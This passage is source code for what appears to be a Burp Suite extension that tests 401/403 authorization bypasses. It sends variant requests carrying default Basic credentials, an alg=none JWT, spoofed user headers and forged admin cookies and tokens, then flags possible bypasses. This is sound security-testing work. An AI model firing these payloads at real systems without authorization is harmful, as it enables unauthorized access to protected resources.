            'group': 'auth', 'id': 'auth:' + rule_id, 'name': name,
            'url': url or target['url'], 'method': target['method'],
            'headers': headers or {}, 'remove_headers': remove_headers or [],
        })

    add('remove-authorization', 'Remove Authorization header',
        remove_headers=['authorization'])
    add('bearer-empty', 'Authorization: Bearer', {'authorization': 'Bearer'})
    add('bearer-null', 'Authorization: Bearer null', {'authorization': 'Bearer null'})
    add('bearer-undefined', 'Authorization: Bearer undefined', {'authorization': 'Bearer undefined'})
    add('bearer-none', 'Authorization: Bearer none', {'authorization': 'Bearer none'})
    add('bearer-zero', 'Authorization: Bearer 0', {'authorization': 'Bearer 0'})
    add('basic-empty', 'Authorization: Basic', {'authorization': 'Basic'})
    add('basic-admin-admin', 'Basic admin:admin',
        {'authorization': 'Basic YWRtaW46YWRtaW4='})
    add('basic-admin-password', 'Basic admin:password',
        {'authorization': 'Basic YWRtaW46cGFzc3dvcmQ='})
    add('basic-test-test', 'Basic test:test',
        {'authorization': 'Basic dGVzdDp0ZXN0'})
    add('basic-guest-guest', 'Basic guest:guest',
        {'authorization': 'Basic Z3Vlc3Q6Z3Vlc3Q='})
    add('basic-root-toor', 'Basic root:toor',
        {'authorization': 'Basic cm9vdDp0b29y'})
    add('jwt-none', 'JWT alg=none',
        {'authorization': 'Bearer eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4ifQ.'})

    for header_name in ['x-forwarded-user', 'x-remote-user', 'x-original-user',
                        'x-authenticated-user', 'x-user', 'x-auth-user',
                        'x-username']:
        add('header:' + header_name, '%s: admin' % header_name,
            {header_name: 'admin'})

    add('x-auth-token', 'X-Auth-Token: admin', {'x-auth-token': 'admin'})
    add('x-api-key', 'X-API-Key: admin', {'x-api-key': 'admin'})
    add('cookie-token', 'Cookie token=admin', {'cookie': 'token=admin'})
    add('cookie-session', 'Cookie session=admin', {'cookie': 'session=admin'})
    add('cookie-auth', 'Cookie auth=admin', {'cookie': 'auth=admin'})

    separator = '&' if '?' in target['url'] else '?'
    add('query-token', 'Query token=admin',
        url=target['url'] + separator + 'token=admin')
    add('query-access-token', 'Query access_token=admin',
        url=target['url'] + separator + 'access_token=admin')
    return attempts




def parse_target(url, method='GET'):
    parsed = urlsplit(url)
    scheme = parsed.scheme or 'http'
    netloc = parsed.netloc
    path = parsed.path or '/'
    query = parsed.query
    return {
        'url': url,
        'scheme': scheme,
        'netloc': netloc,
        'path': path,
        'query': query,
        'origin': '%s://%s' % (scheme, netloc),
        'method': method or 'GET',
    }


def url_with_path(target, path, query=None):
    query = target['query'] if query is None else query
    suffix = ('?' + query) if query else ''
    return target['origin'] + path + suffix


def dedupe_attempts(attempts):
    output = []
    seen = set()
    for attempt in attempts:
        headers = tuple(sorted((str(k).lower(), str(v)) for k, v in (attempt.get('headers') or {}).items()))
        remove_headers = tuple(sorted(str(name).lower() for name in (attempt.get('remove_headers') or [])))
        key = (attempt.get('method'), attempt.get('url'), headers, remove_headers,
               attempt.get('body'))
        if key in seen:
            continue
        seen.add(key)
        output.append(attempt)
    return output


def build_endpoint_attempts(target, options):
    attempts = []
    if options.get('special'):
        attempts.extend(build_path_attempts(target))
    if options.get('normalization'):
        attempts.extend(build_normalization_attempts(target))
    if options.get('segments'):
        attempts.extend(build_segment_attempts(target))
    if options.get('version'):
        attempts.extend(build_version_attempts(target))
    if options.get('framework_path'):
        attempts.extend(build_framework_path_attempts(target))
    if options.get('agartha'):
        attempts.extend(build_agartha_attempts(target))
    if options.get('header'):
        attempts.extend(build_header_attempts(target))
    if options.get('auth'):
        attempts.extend(build_auth_attempts(target))
    if options.get('verb'):
        attempts.extend(build_verb_attempts(target))
    return dedupe_attempts(attempts)


# ---------------------------------------------------------------------------
# HTTP / result helpers
# ---------------------------------------------------------------------------

def classify_finding(baseline, result, is_framework=False):
    status = result.get('status')
    if status is None:
        return ''

    if is_framework:
        if 200 <= status < 300:
            return 'POSSIBLE_BYPASS'
        if (300 <= status < 400 and status != 304) or 500 <= status < 600:
            return 'INTERESTING'
        return ''

    base_status = (baseline or {}).get('status')
    if base_status not in (401, 403):
        return ''

    if 200 <= status < 300:
        return 'POSSIBLE_BYPASS'
    if 300 <= status < 400 and status != 304:
        return 'POSSIBLE_BYPASS'
    if 500 <= status < 600:
        return 'INTERESTING'
    return ''


def response_cell(status, content_length):
    status_text = str(status) if status is not None else 'N/A'
    if content_length is None:
        content_length = 0
    return '%s | %s B' % (status_text, content_length)


def hash_body(helpers, data):
    if data is None:
        return ''
    try:
        return hashlib.sha256(helpers.bytesToString(data)).hexdigest()[:16]
    except Exception:
        return ''


class RateLimiter(object):
    def __init__(self, rate, delay_ms):
        self.rate = float(rate)
        self.delay = float(delay_ms) / 1000.0
        self.interval = ((1.0 / self.rate) if self.rate > 0 else 0.0) + self.delay
        self.next_at = 0.0

    def wait(self):
        if self.interval <= 0:
            return
        now = time.time()
        wait = max(0.0, self.next_at - now)
        self.next_at = max(now, self.next_at) + self.interval
        if wait > 0:
            time.sleep(wait)


def set_header(headers, name, value):
    lower = name.lower()
    output = []
    replaced = False
    for line in headers:
        if ':' not in line:
            output.append(line)
            continue
        existing = line.split(':', 1)[0].strip().lower()
        if existing == lower:
            if not replaced:
                output.append('%s: %s' % (name, value))
                replaced = True
            continue
        output.append(line)
    if not replaced:
        output.append('%s: %s' % (name, value))
    return output


def remove_header(headers, name):
    lower = name.lower()
    return [line for line in headers
            if ':' not in line or line.split(':', 1)[0].strip().lower() != lower]


# ---------------------------------------------------------------------------
# UI helpers
# ---------------------------------------------------------------------------

class FindingsRowFilter(RowFilter):
    def __init__(self, ext):
        self.ext = ext

    def include(self, entry):
        try:
            row = str(entry.getValue(0) or '')
            variant_request = str(entry.getValue(1) or '')
            baseline_response = str(entry.getValue(2) or '')
            variant_response = str(entry.getValue(3) or '')
            possible = str(entry.getValue(4) or '')
            status = variant_response.split('|', 1)[0].strip()

            if self.ext.onlyPossibleCheck.isSelected() and possible not in ('POSSIBLE_BYPASS', 'INTERESTING'):
                return False

            status_filter = str(self.ext.statusFilterCombo.getSelectedItem())
            if status_filter == '2xx (Success)':
                if not status.startswith('2'):
                    return False
            elif status_filter == '3xx (Redirect)':
                if not status.startswith('3'):
                    return False
            elif status_filter == '4xx (Client Err)':
                if not status.startswith('4'):
                    return False
            elif status_filter == '5xx (Server Err)':
                if not status.startswith('5'):
                    return False
            elif status_filter == 'Hide 401/403':
                if status in ('401', '403'):
                    return False
            elif status_filter == 'N/A (No Resp)':
                if status != 'N/A':
                    return False

            query = self.ext.filterTextField.getText().strip().lower()
            if query:
                haystack = ('%s %s %s %s %s' % (
                    row, variant_request, baseline_response,
                    variant_response, possible)).lower()
                if query not in haystack:
                    return False
            return True
        except Exception:
            return True


class FilterDocumentListener(DocumentListener):
    def __init__(self, ext):
        self.ext = ext

    def insertUpdate(self, event):
        self.ext.apply_filters()

    def removeUpdate(self, event):
        self.ext.apply_filters()

    def changedUpdate(self, event):
        self.ext.apply_filters()


class ScanWorker(Runnable):
    def __init__(self, ext):
        self.ext = ext

    def run(self):
        self.ext.scan()


class UIAdd(Runnable):
    def __init__(self, ext, row, message):
        self.ext = ext
        self.row = row
        self.message = message

    def run(self):
        self.ext.resultsModel.addRow(self.row)
        self.ext.update_results_count()
        if self.ext.total_requests:
            self.ext.progressBar.setMaximum(max(1, self.ext.total_requests))
            self.ext.progressBar.setValue(self.ext.sent_requests)
            self.ext.progressBar.setString(
                '%d / %d' % (self.ext.sent_requests, self.ext.total_requests))
        try:
            self.ext._callbacks.printOutput(self.message)
        except Exception:
            pass


class UIFinish(Runnable):
    def __init__(self, ext, summary):
        self.ext = ext
        self.summary = summary

    def run(self):
        self.ext.running = False
        self.ext.startButton.setEnabled(True)
        self.ext.stopButton.setEnabled(False)
        self.ext.summaryLabel.setText(self.summary)
        self.ext.progressBar.setMaximum(max(1, self.ext.total_requests))
        self.ext.progressBar.setValue(self.ext.sent_requests)
        self.ext.progressBar.setString(
            '%d / %d' % (self.ext.sent_requests, self.ext.total_requests))
        self.ext.update_results_count()
        try:
            self.ext._callbacks.printOutput(self.summary)
        except Exception:
            pass


class SelectionListener(ListSelectionListener):
    def __init__(self, ext):
        self.ext = ext

    def valueChanged(self, event):
        try:
            if event.getValueIsAdjusting():
                return
            view_row = self.ext.resultsTable.getSelectedRow()
            if view_row < 0:
                return
            model_row = self.ext.resultsTable.convertRowIndexToModel(view_row)
            row = str(self.ext.resultsModel.getValueAt(model_row, 0))
            key = 'result|%s' % row
            data = self.ext.response_store.get(key)
            if not data:
                return
            self.ext._current_service = data.get('http_service')
            req_bytes = data.get('request_bytes') or self.ext._helpers.stringToBytes('')
            resp_bytes = data.get('response_bytes') or self.ext._helpers.stringToBytes('')
            self.ext._current_request = req_bytes
            self.ext._current_response = resp_bytes
            self.ext.requestViewer.setMessage(req_bytes, True)
            self.ext.responseViewer.setMessage(resp_bytes, False)
            self.ext.requestViewer.getComponent().revalidate()
            self.ext.requestViewer.getComponent().repaint()
            self.ext.responseViewer.getComponent().revalidate()
            self.ext.responseViewer.getComponent().repaint()
        except Exception:
            err = traceback.format_exc()
            Log.log('VIEWER', 'valueChanged', 'ERR', err)
            try:
                self.ext._callbacks.printError(err)
            except Exception:
                pass


# ---------------------------------------------------------------------------
# Main extension
# ---------------------------------------------------------------------------

class BurpExtender(IBurpExtender, ITab, IContextMenuFactory,
                   IMessageEditorController, IExtensionStateListener):
    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        self.results = []
        self.queue = []
        self.response_store = {}
        self._current_service = None
        self._current_request = None
        self._current_response = None
        self.running = False
        self.stop_requested = False
        self.unloaded = False
        self.total_requests = 0
        self.sent_requests = 0
        self.max_requests = 0
        self.rate_limiter = None
        self.pending_queue = []
        self.pending_options = {}
        callbacks.setExtensionName(TOOL_NAME + ' v' + VERSION)
        self._ui()
        callbacks.addSuiteTab(self)
        callbacks.registerContextMenuFactory(self)
        callbacks.registerExtensionStateListener(self)
        try:
            callbacks.printOutput(TOOL_NAME + ' v' + VERSION)
            callbacks.printOutput('Author: ' + AUTHOR + ' | ' + CREDITS)
            callbacks.printOutput(AGARTHA_CREDIT)
        except Exception:
            pass

    def extensionUnloaded(self):
        self.unloaded = True
        self.stop_requested = True
        self.running = False
        Log.log('EXT', 'extensionUnloaded', 'INFO', 'Stop requested')

    def getHttpService(self):
        return self._current_service

    def getRequest(self):
        return self._current_request

    def getResponse(self):
        return self._current_response

    def _ui(self):
        self.root = JPanel(BorderLayout())

        toolbar = JToolBar()
        toolbar.setFloatable(False)
        toolbar.setRollover(True)
        self.startButton = JButton('Run', actionPerformed=self.run_all)
        self.stopButton = JButton('Stop', actionPerformed=self.stop_scan)
        self.stopButton.setEnabled(False)
        self.queueLabel = JLabel('Queue: 0')
        self.summaryLabel = JLabel('Ready')
        self.progressBar = JProgressBar(0, 100)
        self.progressBar.setStringPainted(True)
        self.progressBar.setString('0 / 0')
        self.progressBar.setPreferredSize(Dimension(180, 16))
        self.resultsLabel = JLabel('Results: 0')
        toolbar.add(self.startButton)
        toolbar.add(self.stopButton)
        toolbar.add(JButton('Estimate', actionPerformed=self.show_estimate))
        toolbar.addSeparator()
        toolbar.add(JButton('Clear Queue', actionPerformed=self.clear_queue))
        toolbar.add(JButton('Clear Results', actionPerformed=self.clear_results))
        toolbar.add(JButton('Export HAR', actionPerformed=self.export_har))
        toolbar.addSeparator()
        toolbar.add(self.summaryLabel)
        toolbar.add(Box.createHorizontalStrut(18))
        toolbar.add(self.queueLabel)
        toolbar.add(Box.createHorizontalGlue())
        toolbar.add(self.progressBar)
        toolbar.add(self.resultsLabel)

        self.optionsPanel = JPanel(FlowLayout(FlowLayout.LEFT, 8, 4))
        rate_group = JPanel(BorderLayout())
        rate_group.setBorder(BorderFactory.createTitledBorder('Rate Limiting'))
        rate_form = self._new_form()
        self.rateField = JTextField('5', 6)
        self.delayField = JTextField('0', 6)
        self.maxField = JTextField('0', 7)
        self._form_row(rate_form, 0, 'Rate (req/sec):', self.rateField)
        self._form_row(rate_form, 1, 'Delay (ms):', self.delayField)
        self._form_row(rate_form, 2, 'Max requests:', self.maxField)
        rate_group.add(rate_form, BorderLayout.NORTH)

        payload_group = JPanel(BorderLayout())
        payload_group.setBorder(BorderFactory.createTitledBorder('Payload Groups'))
        payload_grid = JPanel(GridBagLayout())
        self.specialCheck = JCheckBox('Special path (3)', True)
        self.normalizationCheck = JCheckBox('Normalization (42)', True)
        self.segmentCheck = JCheckBox('Segment case/encode', True)
        self.versionCheck = JCheckBox('Version', True)
        self.frameworkPathCheck = JCheckBox('Framework path (11)', True)
        self.agarthaCheck = JCheckBox('Agartha 403 corpus', True)
        self.headerCheck = JCheckBox('Header checks', True)
        self.authCheck = JCheckBox('Auth / token (401)', True)
        self.verbCheck = JCheckBox('Verb checks', True)
        self.frameworkCheck = JCheckBox('Framework probes (116/origin)', True)
        checkbox_list = (self.specialCheck, self.normalizationCheck,
                         self.segmentCheck, self.versionCheck,
                         self.frameworkPathCheck, self.agarthaCheck,
                         self.headerCheck, self.authCheck,
                         self.verbCheck, self.frameworkCheck)
        for index, checkbox in enumerate(checkbox_list):
            constraints = GridBagConstraints()
            constraints.gridx = index % 2
            constraints.gridy = index // 2
            constraints.anchor = GridBagConstraints.WEST
            constraints.fill = GridBagConstraints.NONE
            constraints.insets = Insets(2, 4, 2, 4)
            constraints.weightx = 0.0
            payload_grid.add(checkbox, constraints)
        payload_group.add(payload_grid, BorderLayout.NORTH)

        self.optionsPanel.add(rate_group)
        self.optionsPanel.add(payload_group)

        self.resultsModel = DefaultTableModel(
            ['#', 'Variant Request', 'Baseline Response',
             'Variant Response', 'Finding'], 0)
        self.resultsTable = JTable(self.resultsModel)
        self.sorter = TableRowSorter(self.resultsModel)
        self.sorter.setRowFilter(FindingsRowFilter(self))
        self.resultsTable.setRowSorter(self.sorter)
        self.resultsTable.getSelectionModel().addListSelectionListener(SelectionListener(self))
        for index, width in enumerate([34, 540, 170, 170, 110]):
            self.resultsTable.getColumnModel().getColumn(index).setPreferredWidth(width)
        self._style_table(self.resultsTable)

        filterBar = JPanel(FlowLayout(FlowLayout.LEFT, 6, 2))
        filterBar.add(JLabel('Search:'))
        self.filterTextField = JTextField(22)
        self.filterTextField.getDocument().addDocumentListener(FilterDocumentListener(self))
        filterBar.add(self.filterTextField)
        filterBar.add(JLabel('Status:'))
        self.statusFilterCombo = JComboBox([
            'All Statuses', 'Hide 401/403', '2xx (Success)',
            '3xx (Redirect)', '4xx (Client Err)', '5xx (Server Err)',
            'N/A (No Resp)'
        ])
        self.statusFilterCombo.addActionListener(lambda event: self.apply_filters())
        filterBar.add(self.statusFilterCombo)
        self.onlyPossibleCheck = JCheckBox('Findings only', True)
        self.onlyPossibleCheck.addActionListener(lambda event: self.apply_filters())
        filterBar.add(self.onlyPossibleCheck)
        filterBar.add(JButton('Reset', actionPerformed=self.reset_filters))

        findingsPanel = JPanel(BorderLayout())
        findingsPanel.setBorder(BorderFactory.createEmptyBorder(12, 12, 12, 12))
        findingsPanel.add(filterBar, BorderLayout.NORTH)
        findingsPanel.add(JScrollPane(self.resultsTable), BorderLayout.CENTER)

        self.queueModel = DefaultTableModel(['#', 'Method', 'URL'], 0)
        self.queueTable = JTable(self.queueModel)
        self.queueTable.setAutoCreateRowSorter(True)
        self.queueTable.setSelectionMode(ListSelectionModel.MULTIPLE_INTERVAL_SELECTION)
        self.queueTable.getColumnModel().getColumn(0).setPreferredWidth(36)
        self.queueTable.getColumnModel().getColumn(1).setPreferredWidth(70)
        self.queueTable.getColumnModel().getColumn(2).setPreferredWidth(620)
        self._style_table(self.queueTable)
        queuePanel = JPanel(BorderLayout())
        queuePanel.setBorder(BorderFactory.createEmptyBorder(12, 12, 12, 12))
        queuePanel.add(JScrollPane(self.queueTable), BorderLayout.CENTER)

        self.innerTabs = JTabbedPane()
        self.innerTabs.addTab('Findings', findingsPanel)
        self.innerTabs.addTab('Queue', queuePanel)

        self.requestViewer = self._callbacks.createMessageEditor(self, False)
        self.responseViewer = self._callbacks.createMessageEditor(self, False)
        viewers = JSplitPane(
            JSplitPane.HORIZONTAL_SPLIT,
            self.requestViewer.getComponent(),
            self.responseViewer.getComponent()
        )
        viewers.setResizeWeight(0.5)

        mainSplit = JSplitPane(JSplitPane.VERTICAL_SPLIT, self.innerTabs, viewers)
        mainSplit.setResizeWeight(0.55)
        mainSplit.setOneTouchExpandable(True)

        self.root.add(toolbar, BorderLayout.NORTH)
        self.root.add(mainSplit, BorderLayout.CENTER)
        self.root.add(self.optionsPanel, BorderLayout.SOUTH)
        for component in (self.root, self.innerTabs, findingsPanel, queuePanel,
                          self.optionsPanel, self.resultsTable, self.queueTable):
            try:
                self._callbacks.customizeUiComponent(component)
            except Exception:
                pass

    def _style_table(self, table):
        try:
            table.setFillsViewportHeight(True)
        except Exception:
            pass

    def _new_form(self):
        form = JPanel(GridBagLayout())
        form.setBorder(BorderFactory.createEmptyBorder(6, 6, 6, 6))
        return form

    def _form_row(self, form, row, label, component):
        label_constraints = GridBagConstraints()
        label_constraints.gridx = 0
        label_constraints.gridy = row
        label_constraints.anchor = GridBagConstraints.WEST
        label_constraints.insets = Insets(3, 3, 3, 10)
        label_constraints.weightx = 0.0
        form.add(JLabel(label), label_constraints)

        field_constraints = GridBagConstraints()
        field_constraints.gridx = 1
        field_constraints.gridy = row
        field_constraints.anchor = GridBagConstraints.WEST
        field_constraints.fill = GridBagConstraints.HORIZONTAL
        field_constraints.insets = Insets(3, 3, 3, 3)
        field_constraints.weightx = 0.0
        form.add(component, field_constraints)

    def apply_filters(self):
        try:
            self.sorter.sort()
            self.update_results_count()
        except Exception:
            pass

    def reset_filters(self, event):
        self.filterTextField.setText('')
        self.statusFilterCombo.setSelectedIndex(0)
        self.onlyPossibleCheck.setSelected(True)
        self.apply_filters()

    def update_results_count(self):
        self.resultsLabel.setText('Results: %d / %d' % (
            self.resultsTable.getRowCount(), self.resultsModel.getRowCount()))

    def getTabCaption(self):
        return '401/403 v1.8'

    def getUiComponent(self):
        return self.root

    def createMenuItems(self, invocation):
        items = ArrayList()
        items.add(JMenuItem(
            'Send to Authorization-Check Engine',
            actionPerformed=lambda event: self.enqueue_requests(invocation)))
        return items

    # -- queue --------------------------------------------------------------

    def enqueue_requests(self, invocation):
        if self.running:
            return
        added = 0
        for message in invocation.getSelectedMessages() or []:
            template = self.template_from_message(message)
            if template and self.add_template(template):
                added += 1
        if added:
            self.update_queue_count()

    def clear_queue(self, event):
        if self.running:
            JOptionPane.showMessageDialog(self.root, 'Stop the scan first.')
            return
        if not self.queue:
            return
        self.queue = []
        self.refresh_queue_model()

    def add_template(self, template):
        key = '%s|%s|%s' % (template['method'], template['url'], template.get('body', ''))
        for existing in self.queue:
            existing_key = '%s|%s|%s' % (existing['method'], existing['url'],
                                         existing.get('body', ''))
            if existing_key == key:
                return False
        self.queue.append(template)
        self.refresh_queue_model()
        return True

    def remove_selected_queue(self, event):
        if self.running:
            JOptionPane.showMessageDialog(self.root, 'Stop the scan first.')
            return
        rows = self.queueTable.getSelectedRows()
        if not rows:
            JOptionPane.showMessageDialog(self.root, 'Select one or more rows first.')
            return
        model_rows = sorted(set(
            self.queueTable.convertRowIndexToModel(row) for row in rows
        ), reverse=True)
        for index in model_rows:
            if 0 <= index < len(self.queue):
                del self.queue[index]
        self.refresh_queue_model()

    def refresh_queue_model(self):
        self.queueModel.setRowCount(0)
        for index, template in enumerate(self.queue):
            self.queueModel.addRow([str(index + 1), template['method'], template['url']])
        self.update_queue_count()

    def update_queue_count(self):
        self.queueLabel.setText('Queue: %d' % len(self.queue))

    def template_from_message(self, message):
        try:
            info = self._helpers.analyzeRequest(message)
            service = message.getHttpService()
            request = message.getRequest()
            headers = list(info.getHeaders())
            if not headers:
                return None
            first = headers[0].split(' ', 2)
            method = first[0]
            target = first[1] if len(first) > 1 else '/'
            if target.startswith('http://') or target.startswith('https://'):
                parsed = urlsplit(target)
                origin = '%s://%s' % (parsed.scheme, parsed.netloc)
                path = parsed.path or '/'
                query = parsed.query
            else:
                parsed = urlsplit(target)
                protocol = service.getProtocol()
                host = service.getHost()
                port = service.getPort()
                default_port = 443 if protocol == 'https' else 80
                if port == -1:
                    port = default_port
                netloc = host if port == default_port else '%s:%d' % (host, port)
                origin = '%s://%s' % (protocol, netloc)
                path = parsed.path or '/'
                query = parsed.query
            url = origin + path + (('?' + query) if query else '')
            body_offset = info.getBodyOffset()
            body = self._helpers.bytesToString(request[body_offset:])
            header_lines = headers[1:]
            return {
                'method': method, 'url': url, 'origin': origin,
                'path': path, 'query': query, 'headers': header_lines,
                'body': body, 'service': service, 'source': 'Burp',
            }
        except Exception:
            err = traceback.format_exc()
            Log.log('QUEUE', 'template_from_message', 'ERR', err)
            return None

    def options(self):
        return {
            'special': self.specialCheck.isSelected(),
            'normalization': self.normalizationCheck.isSelected(),
            'segments': self.segmentCheck.isSelected(),
            'version': self.versionCheck.isSelected(),
            'framework_path': self.frameworkPathCheck.isSelected(),
            'agartha': self.agarthaCheck.isSelected(),
            'header': self.headerCheck.isSelected(),
            'auth': self.authCheck.isSelected(),
            'verb': self.verbCheck.isSelected(),
            'framework': self.frameworkCheck.isSelected(),
        }

    def parse_rate(self):
        try:
            rate = float(self.rateField.getText().strip() or '0')
            delay = int(self.delayField.getText().strip() or '0')
            maximum = int(self.maxField.getText().strip() or '0')
        except Exception:
            JOptionPane.showMessageDialog(self.root, 'Rate, delay, and max must be numeric.')
            return None
        if rate < 0 or delay < 0 or maximum < 0:
            JOptionPane.showMessageDialog(self.root, 'Rate, delay, and max cannot be negative.')
            return None
        return rate, delay, maximum

    def count_plan(self, templates, options):
        total = 0
        origins = set()
        for template in templates:
            target = parse_target(template['url'], template['method'])
            total += 1 + len(build_endpoint_attempts(target, options))
            origins.add(template.get('origin'))
        if options.get('framework'):
            total += len(origins) * len(FRAMEWORK_PROBES)
        return total

    def format_duration(self, seconds):
        if seconds is None:
            return 'unlimited'
        seconds = int(round(seconds))
        if seconds < 60:
            return '%ds' % seconds
        minutes, seconds = divmod(seconds, 60)
        if minutes < 60:
            return '%dm %02ds' % (minutes, seconds)
        hours, minutes = divmod(minutes, 60)
        return '%dh %02dm' % (hours, minutes)

    def estimate_eta(self, total, rate, delay):
        if rate <= 0 and delay <= 0:
            return None
        interval = (1.0 / rate if rate > 0 else 0.0) + (delay / 1000.0)
        return total * interval

    def show_estimate(self, event):
        if not self.queue:
            JOptionPane.showMessageDialog(self.root, 'Queue is empty.')
            return
        parsed = self.parse_rate()
        if parsed is None:
            return
        rate, delay, maximum = parsed
        total = self.count_plan(self.queue, self.options())
        if maximum and total > maximum:
            total = maximum
        eta = self.format_duration(self.estimate_eta(total, rate, delay))
        JOptionPane.showMessageDialog(
            self.root,
            'Max requests: %d\nRate: %s\nDelay: %d ms\nETA: %s' % (
                total,
                ('unlimited' if rate <= 0 else '%s req/sec' % rate),
                delay,
                eta))

    def run_all(self, event):
        if self.running:
            return
        templates = list(self.queue)
        if not templates:
            JOptionPane.showMessageDialog(self.root, 'Queue is empty.')
            return
        parsed = self.parse_rate()
        if parsed is None:
            return
        rate, delay, maximum = parsed
        options = self.options()
        total = self.count_plan(templates, options)
        if maximum and total > maximum:
            total = maximum
        if total <= 0:
            JOptionPane.showMessageDialog(self.root, 'No requests would be sent.')
            return

        self.stop_requested = False
        self.running = True
        self.total_requests = total
        self.sent_requests = 0
        self.max_requests = maximum
        self.pending_queue = templates
        self.pending_options = options
        self.rate_limiter = RateLimiter(rate, delay)
        self.progressBar.setMaximum(max(1, total))
        self.progressBar.setValue(0)
        self.progressBar.setString('0 / %d' % total)
        self.startButton.setEnabled(False)
        self.stopButton.setEnabled(True)
        self.summaryLabel.setText('Running %d requests...' % total)
        worker = Thread(ScanWorker(self))
        worker.setDaemon(True)
        worker.start()

    def stop_scan(self, event):
        self.stop_requested = True
        self.summaryLabel.setText('Stopping after current request...')

    def should_stop(self):
        if self.unloaded:
            return True
        if self.stop_requested:
            return True
        if self.max_requests and self.sent_requests >= self.max_requests:
            self.stop_requested = True
            Log.log('SCAN', 'should_stop', 'INFO', 'Max request limit reached')
            return True
        return False

    def scan(self):
        summary = 'Scan complete'
        try:
            templates = list(self.pending_queue)
            options = self.pending_options
            for template in templates:
                if self.should_stop():
                    break
                target = parse_target(template['url'], template['method'])
                baseline_attempt = {
                    'group': 'baseline', 'id': 'baseline', 'name': 'Original API call',
                    'url': template['url'], 'method': template['method'], 'headers': {},
                }
                baseline = self.send_attempt(template, baseline_attempt, None, None, options)
                if baseline is None:
                    continue
                attempts = build_endpoint_attempts(target, options)
                for attempt in attempts:
                    if self.should_stop():
                        break
                    self.send_attempt(template, attempt, baseline, target, options)

            if options.get('framework') and not self.should_stop():
                seen_origins = set()
                for template in templates:
                    origin = template.get('origin')
                    if not origin or origin in seen_origins:
                        continue
                    seen_origins.add(origin)
                    for category, name, path in FRAMEWORK_PROBES:
                        if self.should_stop():
                            break
                        probe_attempt = {
                            'group': 'framework', 'id': 'framework:' + category,
                            'name': '%s: %s' % (category, name),
                            'url': origin + path, 'method': 'GET', 'headers': {},
                            'body': '',
                        }
                        self.send_attempt(template, probe_attempt, None, None, options)
                    if self.should_stop():
                        break

            summary = self.build_summary()
        except Exception:
            summary = 'Scan failed: %s' % traceback.format_exc().splitlines()[-1]
            try:
                self._callbacks.printError(traceback.format_exc())
            except Exception:
                pass
        SwingUtilities.invokeLater(UIFinish(self, summary))

    def build_summary(self):
        possible = 0
        interesting = 0
        errors = 0
        for entry in self.results:
            finding = entry.get('_finding', '')
            if finding == 'POSSIBLE_BYPASS':
                possible += 1
            elif finding == 'INTERESTING':
                interesting += 1
            if entry.get('response', {}).get('status') in (0, 500, 502, 503, 504):
                errors += 1
        return 'Sent %d requests | POSSIBLE_BYPASS %d | INTERESTING %d | errors %d' % (
            self.sent_requests, possible, interesting, errors)

    # -- request / response -------------------------------------------------

    def build_request(self, template, attempt):
        target = parse_target(attempt['url'])
        method = attempt.get('method') or template['method']
        path = target['path'] + (('?' + target['query']) if target['query'] else '')
        headers = list(template.get('headers') or [])
        headers = set_header(headers, 'Host', target['netloc'])
        for name, value in (attempt.get('headers') or {}).items():
            headers = set_header(headers, name, value)
        for name in attempt.get('remove_headers') or []:
            headers = remove_header(headers, name)
        headers = remove_header(headers, 'Content-Length')
        headers = remove_header(headers, 'Transfer-Encoding')
        body = attempt.get('body', template.get('body', ''))
        if method == 'HEAD':
            body = ''
        if body is None:
            body = ''
        body_bytes = self._helpers.stringToBytes(body)
        if len(body_bytes) > 0:
            headers.append('Content-Length: %d' % len(body_bytes))
        request_line = '%s %s HTTP/1.1' % (method, path)
        return self._helpers.buildHttpMessage([request_line] + headers, body_bytes)

    def send_attempt(self, template, attempt, baseline, target, options):
        if self.should_stop():
            return None
        if self.rate_limiter:
            self.rate_limiter.wait()
        self.sent_requests += 1
        started_dt = datetime.datetime.utcnow().strftime(
            '%Y-%m-%dT%H:%M:%S.%f')[:-3] + 'Z'
        started = time.time()
        request_bytes = None
        response_bytes = None
        try:
            request_bytes = self.build_request(template, attempt)
            response = self._callbacks.makeHttpRequest(template['service'], request_bytes)
            if response and response.getResponse():
                response_bytes = response.getResponse()
                response_copy = jarray.array(response_bytes, 'b')
                response_info = self._helpers.analyzeResponse(response_copy)
                status = response_info.getStatusCode()
                body_offset = response_info.getBodyOffset()
                body_len = len(response_copy) - body_offset
                status_text = ''
                length = len(response_copy)
            else:
                response_copy = None
                response_info = None
                status = None
                body_len = 0
                status_text = 'No Response'
                length = 0
        except Exception:
            response_copy = None
            response_info = None
            status = None
            body_len = 0
            status_text = 'Error'
            length = 0
            Log.log('SCAN', 'send_attempt', 'ERR', traceback.format_exc())

        if request_bytes is None:
            request_bytes = self._helpers.buildHttpMessage(
                ['%s / HTTP/1.1' % (attempt.get('method') or template['method'])],
                self._helpers.stringToBytes(''))

        elapsed_ms = int((time.time() - started) * 1000)
        method = attempt.get('method') or template['method']
        body_bytes = None
        if response_copy is not None and response_info is not None:
            body_bytes = response_copy[response_info.getBodyOffset():]
        result = {
            'status': status, 'length': length, 'body_len': body_len,
            'body_hash': hash_body(self._helpers, body_bytes),
            'response_bytes': response_copy, 'response_info': response_info,
            'request_bytes': request_bytes,
        }

        if attempt['group'] == 'baseline':
            finding = ''
            baseline_response = response_cell(status, body_len)
            variant_response = 'N/A'
        elif attempt['group'] == 'framework':
            finding = classify_finding(None, result, True)
            baseline_response = 'N/A'
            variant_response = response_cell(status, body_len)
        else:
            finding = classify_finding(baseline or {}, result)
            baseline_response = response_cell(
                (baseline or {}).get('status'),
                (baseline or {}).get('body_len', 0))
            variant_response = response_cell(status, body_len)

        variant_request = '%s | %s' % (method, attempt['url'])
        self.add_result(template, attempt, variant_request, baseline_response,
                        variant_response, finding, request_bytes, response_copy,
                        elapsed_ms, started_dt)
        return result

    def add_result(self, template, attempt, variant_request, baseline_response,
                   variant_response, finding, request_bytes, response_bytes,
                   elapsed_ms, started_dt):
        group = attempt['group']
        rule = attempt['id']
        url = attempt['url']
        row_number = len(self.results) + 1
        key = 'result|%d' % row_number
        self.response_store[key] = {
            'http_service': template['service'],
            'request_bytes': jarray.array(request_bytes, 'b') if request_bytes else None,
            'response_bytes': response_bytes,
        }
        har_entry = self._build_har_entry(
            started_dt, elapsed_ms, url, request_bytes, response_bytes)
        har_entry['_finding'] = finding
        self.results.append(har_entry)
        check = '%s:%s' % (group, rule)
        row = [str(row_number), variant_request, baseline_response,
               variant_response, finding]
        label = finding or 'ok'
        SwingUtilities.invokeLater(UIAdd(self, row, '[%s] %s %s' % (
            label, variant_request, check)))

